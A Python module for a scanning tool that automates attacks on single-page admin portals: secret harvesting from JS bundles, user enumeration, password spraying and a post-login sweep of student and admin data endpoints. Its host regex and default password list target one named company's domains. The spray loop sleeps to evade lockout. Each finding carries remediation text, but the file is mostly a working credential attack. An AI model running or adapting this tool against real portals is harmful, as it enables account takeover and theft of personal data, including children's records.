"""Portal Deep-Dive Skill — automated SPA admin portal investigation.

Pipeline:
  1. JS Bundle Analysis  — fetch app.js + chunks, extract API paths & secrets
  2. Login Flow Mapping  — identify check/user + auth endpoints from JS
  3. User Enumeration    — differential error oracle on check/user endpoint
  4. Credential Spraying — spray a wordlist against enumerated users
  5. Post-Auth Sweep     — use acquired token to probe sensitive endpoints
  6. CORS Check          — test origin reflection
  7. Secret Census       — flag payment keys, AWS keys, JWT secrets in bundles

Credentials are NEVER hardcoded — callers supply wordlist and email seeds.
All findings carry full request/response evidence for the audit report.
"""
from __future__ import annotations

import json
import re
import time
from dataclasses import dataclass, field
from typing import Optional
from urllib.parse import urljoin, urlparse

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

_HEADERS = {
    "User-Agent": "Mozilla/5.0 (security-audit; authorized)",
    "Accept": "*/*",
}

_DEFAULT_PORTAL_HEADERS = {
    **_HEADERS,
    "platForm": "ios",
    "AppVersion": "1.0.0",
}

# Common passwords to try — no live credentials embedded
DEFAULT_WORDLIST: list[str] = [
    "Admin@123", "admin@123", "Admin123", "Password@123",
    "Welcome@123", "Welcome1", "Test@123", "Test1234",
    "India@123", "Qwerty@123", "FirstCry@123", "Firstcry@123",
    "Brainbees@123", "Intellitots@123", "admin", "password",
    "123456", "12345678", "FirstCry2024", "FirstCry2025",
]

# Patterns to find secrets inside JS bundles
_SECRET_PATTERNS: list[tuple[str, re.Pattern]] = [
    ("RAZORPAY_LIVE_KEY",   re.compile(r"rzp_live_[A-Za-z0-9]{16,}")),
    ("RAZORPAY_TEST_KEY",   re.compile(r"rzp_test_[A-Za-z0-9]{16,}")),
    ("AWS_ACCESS_KEY",      re.compile(r"(?:AKIA|ASIA|AROA)[A-Z0-9]{16}")),
    ("JWT_TOKEN",           re.compile(r"eyJ[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{20,}")),
    ("VUE_APP_ENV",         re.compile(r'VUE_APP_[A-Z_]{3,40}["\s]*:["\s]*["\']([^"\']{4,120})["\']')),
    ("REACT_APP_ENV",       re.compile(r'REACT_APP_[A-Z_]{3,40}["\s]*:["\s]*["\']([^"\']{4,120})["\']')),
    ("API_URL",             re.compile(r'(?:API_URL|apiUrl|baseURL)["\s]*[:=]["\s]*["\']?(https?://[^\s"\'<>]{6,120})')),
    ("HARDCODED_SECRET",    re.compile(r'(?i)(?:secret|private_key|app_secret)\s*[=:]\s*["\']([^\s"\']{6,80})')),
    ("DB_URL",              re.compile(r"(?i)((?:mysql|postgres|mongodb|redis)://[^\s\"'<>]{6,200})")),
    ("EMAIL_IN_BUNDLE",     re.compile(r"[a-zA-Z0-9._%+\-]+@(?!example|npmjs|github|schema|w3\.org|sentry)[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}")),
    ("INTERNAL_HOST",       re.compile(r"https?://[a-z0-9\-]+\.(?:fcappservices\.in|ae1stcry\.com|brainbees\.com|firstcry\.com|rocketbees\.in)[^\s\"'<>]*", re.I)),
    ("PRIVATE_IP",          re.compile(r"(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3})")),
]

# API paths to sweep post-auth
_POST_AUTH_PATHS: list[str] = [
    "/api/admin/me",
    "/api/student/list",
    "/api/student/all",
    "/api/admin/users",
    "/api/admin/list",
    "/api/admin/students",
    "/api/enquiry",
    "/api/enquiry/list",
    "/api/enquiry/all",
    "/api/franchisee/active",
    "/api/admin/settings",
    "/api/dashboard-by-role/",
    "/api/online-meeting/meeting-info",
]


@dataclass
class PortalFinding:
    severity: str          # CRITICAL | HIGH | MEDIUM | LOW | INFO
    title: str
    endpoint: str
    evidence: str          # full request + response snippet
    remediation: str
    cvss: float = 0.0
    module: str = "portal_deepdive"
    confirmed: bool = True

    def to_dict(self) -> dict:
        return {
            "severity": self.severity,
            "title": self.title,
            "endpoint": self.endpoint,
            "evidence": self.evidence,
            "remediation": self.remediation,
            "cvss": self.cvss,
            "module": self.module,
            "confirmed": self.confirmed,
        }


class PortalDeepDive:
    """Runs the full SPA admin portal investigation against one target URL."""

    def __init__(self, base_url: str, timeout: int = 10,
                 extra_headers: Optional[dict] = None):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update(_DEFAULT_PORTAL_HEADERS)
        if extra_headers:
            self.session.headers.update(extra_headers)
        self._findings: list[PortalFinding] = []
        self._js_chunks: list[str] = []
        self._login_check_url: Optional[str] = None
        self._login_post_url: Optional[str] = None
        self._auth_token: Optional[str] = None
        self._discovered_emails: list[str] = []

    # ── Step 1: HTML fetch + JS chunk extraction ─────────────────────────

    def _fetch_html_and_chunks(self) -> None:
        try:
            r = self.session.get(self.base_url, timeout=self.timeout)
        except Exception:
            return
        html = r.text
        src_re  = re.compile(r'src=["\']([^"\']*\.js[^"\']*)["\']')
        href_re = re.compile(r'href=["\']([^"\']*\.js[^"\']*)["\']')
        raw = src_re.findall(html) + href_re.findall(html)
        for path in raw:
            url = path if path.startswith("http") else urljoin(self.base_url + "/", path.lstrip("/"))
            if url not in self._js_chunks:
                self._js_chunks.append(url)

    # ── Step 2: JS bundle analysis ────────────────────────────────────────

    def _analyze_bundle(self, url: str) -> None:
        try:
            r = self.session.get(url, timeout=self.timeout)
            if r.status_code != 200:
                return
            text = r.text
        except Exception:
            return

        seen_vals: set[str] = set()

        for label, pattern in _SECRET_PATTERNS:
            for m in pattern.finditer(text):
                val = (m.group(1) if m.lastindex else m.group(0)).strip()[:200]
                if val in seen_vals or len(val) < 4:
                    continue
                seen_vals.add(val)

                if label == "EMAIL_IN_BUNDLE" and "@" in val:
                    if val not in self._discovered_emails:
                        self._discovered_emails.append(val)

                sev = (
                    "CRITICAL" if label in ("RAZORPAY_LIVE_KEY", "AWS_ACCESS_KEY",
                                            "HARDCODED_SECRET", "DB_URL")
                    else "HIGH" if label in ("JWT_TOKEN", "VUE_APP_ENV",
                                             "REACT_APP_ENV", "API_URL")
                    else "MEDIUM"
                )

                ctx_start = max(0, m.start() - 60)
                ctx_end   = min(len(text), m.end() + 60)
                ctx = text[ctx_start:ctx_end].replace("\n", " ")[:200]

                self._findings.append(PortalFinding(
                    severity=sev,
                    title=f"[JS BUNDLE] {label}: {val[:60]}",
                    endpoint=url,
                    evidence=f"Bundle: {url}\nMatch: {val}\nContext: ...{ctx}...",
                    remediation=(
                        "Remove secret from frontend bundle. Move to server-side "
                        "environment variable. Rotate the exposed credential immediately."
                    ),
                    cvss=9.1 if sev == "CRITICAL" else 7.4 if sev == "HIGH" else 5.3,
                ))

        # Detect login API endpoints
        api_re = re.compile(r"""["'](/api/[a-zA-Z0-9/_\-]{3,80})["']""")
        for m in api_re.finditer(text):
            path = m.group(1)
            if "check/user" in path and not self._login_check_url:
                self._login_check_url = self.base_url + path
            if "auth/local" in path and not self._login_post_url:
                self._login_post_url = self.base_url + path

    def _run_js_analysis(self) -> None:
        self._fetch_html_and_chunks()
        for url in self._js_chunks[:60]:
            self._analyze_bundle(url)

    # ── Step 3: User enumeration ──────────────────────────────────────────

    def _enumerate_user(self, identifier: str) -> Optional[dict]:
        if not self._login_check_url:
            return None
        try:
            r = self.session.get(
                self._login_check_url,
                params={"input": identifier, "projectUrl": self.base_url},
                timeout=self.timeout,
            )
            data = r.json()
        except Exception:
            return None

        msg = data.get("message", "")

        if "valid username" in msg.lower():
            return None  # does not exist

        if "deactivated" in msg.lower():
            self._findings.append(PortalFinding(
                severity="MEDIUM",
                title=f"[USER ENUM] Account exists but deactivated: {identifier}",
                endpoint=self._login_check_url,
                evidence=(
                    f"GET {self._login_check_url}?input={identifier}\n"
                    f"Response: {json.dumps(data)}\n"
                    f"Oracle: 'deactivated' message leaks account existence."
                ),
                remediation=(
                    "Normalize error messages — return identical response "
                    "for non-existent and deactivated accounts."
                ),
                cvss=5.3,
            ))
            return None

        if "referenceID" in data:
            self._findings.append(PortalFinding(
                severity="HIGH",
                title=f"[USER ENUM] Valid account confirmed: {identifier}",
                endpoint=self._login_check_url,
                evidence=(
                    f"GET {self._login_check_url}?input={identifier}\n"
                    f"Response: {json.dumps(data)}\n"
                    f"Oracle: success JSON (with referenceID) differs from "
                    f"'Please enter valid username' — account existence leaked."
                ),
                remediation=(
                    "Return identical response body for valid and invalid accounts. "
                    "Only proceed to the next login step after a consistent acknowledgement."
                ),
                cvss=5.3,
            ))
            return data

        return None

    # ── Step 4: Credential spraying ───────────────────────────────────────

    def _spray_user(self, email: str, wordlist: list[str]) -> Optional[str]:
        if not self._login_post_url:
            return None
        for pwd in wordlist:
            try:
                r = self.session.post(
                    self._login_post_url,
                    json={"email": email, "password": pwd,
                          "projectUrl": self.base_url},
                    timeout=self.timeout,
                )
                data = r.json()
            except Exception:
                continue

            if "token" in data:
                roles = [
                    a.get("role", {}).get("role", "")
                    for a in data.get("access", [])
                ]
                self._findings.append(PortalFinding(
                    severity="CRITICAL",
                    title=f"[AUTH] Login succeeded: {email} — weak password",
                    endpoint=self._login_post_url,
                    evidence=(
                        f"POST {self._login_post_url}\n"
                        f"Body: {{\"email\":\"{email}\",\"password\":\"<REDACTED>\","
                        f"\"projectUrl\":\"{self.base_url}\"}}\n"
                        f"HTTP 200 — JWT token issued\n"
                        f"Roles: {roles}\n"
                        f"superAdmin: {data.get('superAdmin')}"
                    ),
                    remediation=(
                        "Enforce strong password policy (12+ chars, complexity). "
                        "Implement account lockout after 5 failed attempts. "
                        "Enable MFA for all admin accounts. "
                        "Audit all existing accounts for weak passwords immediately."
                    ),
                    cvss=9.8,
                ))
                return data["token"]

            time.sleep(0.3)  # avoid triggering rate-limit / lockout
        return None

    # ── Step 5: Post-auth API sweep ───────────────────────────────────────

    def _post_auth_sweep(self, token: str) -> None:
        auth_headers = {"authorization": token}
        for path in _POST_AUTH_PATHS:
            url = self.base_url + path
            try:
                r = self.session.get(url, headers=auth_headers,
                                     timeout=self.timeout)
            except Exception:
                continue

            if r.status_code == 200:
                try:
                    body = r.json()
                    if isinstance(body, dict):
                        sample_keys = list(body.keys())[:10]
                        row_count   = (
                            body.get("count") or body.get("total") or
                            (len(body.get("rows", [])) if "rows" in body else "?")
                        )
                        sample = f"Keys: {sample_keys}, rows/count: {row_count}"
                    elif isinstance(body, list):
                        first_keys = list(body[0].keys())[:8] if body else []
                        sample = f"Array of {len(body)} items; first item keys: {first_keys}"
                    else:
                        sample = str(body)[:200]
                except Exception:
                    sample = r.text[:200]

                self._findings.append(PortalFinding(
                    severity="CRITICAL",
                    title=f"[POST-AUTH] Sensitive endpoint accessible: {path}",
                    endpoint=url,
                    evidence=(
                        f"GET {url}\n"
                        f"Authorization: <JWT token>\n"
                        f"HTTP {r.status_code} — data returned\n"
                        f"Sample: {sample}"
                    ),
                    remediation=(
                        "Confirm all endpoints enforce role-based authorization. "
                        "Student PII, enquiry data, and admin lists require "
                        "field-level access control in addition to authentication."
                    ),
                    cvss=8.6,
                ))

    # ── Step 6: CORS check ────────────────────────────────────────────────

    def _check_cors(self) -> None:
        netloc = urlparse(self.base_url).netloc
        test_origins = [
            "https://evil.com",
            "null",
            f"https://attacker.{netloc}",
        ]
        for origin in test_origins:
            try:
                r = self.session.get(
                    self.base_url,
                    headers={"Origin": origin},
                    timeout=self.timeout,
                )
            except Exception:
                continue
            acao = r.headers.get("Access-Control-Allow-Origin", "")
            acac = r.headers.get("Access-Control-Allow-Credentials", "")
            if acao in (origin, "*"):
                sev = "CRITICAL" if acac.lower() == "true" else "HIGH"
                impact = (
                    "Cross-origin credentialed data theft possible — attacker "
                    "can read authenticated API responses from any website."
                    if acac.lower() == "true"
                    else "Cross-origin read possible (no credentials)."
                )
                self._findings.append(PortalFinding(
                    severity=sev,
                    title=f"[CORS] Origin reflection → {acao} / ACAC: {acac or 'not set'}",
                    endpoint=self.base_url,
                    evidence=(
                        f"Request Origin: {origin}\n"
                        f"Access-Control-Allow-Origin: {acao}\n"
                        f"Access-Control-Allow-Credentials: {acac}\n"
                        f"Impact: {impact}"
                    ),
                    remediation=(
                        "Maintain an explicit allowlist of trusted origins. "
                        "Never reflect the request Origin header dynamically. "
                        "Set Access-Control-Allow-Credentials: true only when "
                        "the origin is explicitly allowlisted and verified."
                    ),
                    cvss=9.1 if sev == "CRITICAL" else 7.4,
                ))

    # ── Orchestrator ──────────────────────────────────────────────────────

    def run(
        self,
        wordlist: Optional[list[str]] = None,
        seed_emails: Optional[list[str]] = None,
    ) -> list[PortalFinding]:
        """
        Run the full pipeline.

        Args:
            wordlist:    passwords to spray; defaults to DEFAULT_WORDLIST
            seed_emails: additional emails to test beyond those found in JS
        """
        if wordlist is None:
            wordlist = DEFAULT_WORDLIST
        if seed_emails is None:
            seed_emails = []

        # Steps 1 + 2: JS analysis (also populates login URLs + email list)
        self._run_js_analysis()

        # Step 6: CORS (no auth required)
        self._check_cors()

        # Steps 3 + 4: Enumerate users, then spray
        candidates = list(dict.fromkeys(self._discovered_emails + seed_emails))
        for identifier in candidates:
            user_data = self._enumerate_user(identifier)
            if user_data and self._auth_token is None:
                token = self._spray_user(identifier, wordlist)
                if token:
                    self._auth_token = token

        # Step 5: Post-auth sweep
        if self._auth_token:
            self._post_auth_sweep(self._auth_token)

        return self._findings


# ── Top-level entry point ─────────────────────────────────────────────────

def run_portal_deepdive(
    base_url: str,
    wordlist: Optional[list[str]] = None,
    seed_emails: Optional[list[str]] = None,
    extra_headers: Optional[dict] = None,
    persist: bool = True,
    scan_id: Optional[str] = None,
) -> list[dict]:
    """
    Entry point called by scan_launcher / hunter / web route.

    Args:
        base_url:     target portal URL
        wordlist:     passwords to spray (defaults to DEFAULT_WORDLIST)
        seed_emails:  additional emails beyond those found in JS bundles
        extra_headers: extra HTTP headers to send with every request
        persist:      if True, save findings to findings_db (dashboard)
        scan_id:      optional scan_id to link observations to a scan

    Returns:
        List of finding dicts compatible with HuntFinding / findings_db format.
    """
    import datetime as _dt

    scanner = PortalDeepDive(base_url, extra_headers=extra_headers)
    raw = scanner.run(wordlist=wordlist, seed_emails=seed_emails)
    finding_dicts = [f.to_dict() for f in raw]

    if persist and finding_dicts:
        try:
            from . import findings_db as _fdb
            observed_at = _dt.datetime.utcnow().isoformat(timespec="seconds") + "Z"
            report_dir  = f"portal_deepdive_{_dt.datetime.utcnow().strftime('%Y%m%d_%H%M%S')}"
            with _fdb._write_conn() as c:
                for fd in finding_dicts:
                    db_finding = {
                        "target":      base_url,
                        "module":      "portal_deepdive",
                        "title":       fd["title"],
                        "description": fd["evidence"],
                        "severity":    fd["severity"].lower(),
                        "cvss_score":  fd.get("cvss", 0.0),
                        "confidence_score": 90 if fd.get("confirmed") else 60,
                        "validation_status": "confirmed" if fd.get("confirmed") else "probable",
                        "verified":    fd.get("confirmed", False),
                    }
                    fp = _fdb.upsert_finding(c, db_finding, observed_at)
                    _fdb.record_observation(
                        c,
                        fingerprint=fp,
                        report_dir=report_dir,
                        scan_id=scan_id,
                        audit_profile_id=None,
                        audit_profile_label="portal_deepdive",
                        observed_at=observed_at,
                        source="portal_deepdive",
                    )
        except Exception as _e:
            # Never let DB errors hide the findings — just annotate
            for fd in finding_dicts:
                fd["_db_error"] = str(_e)

    return finding_dicts
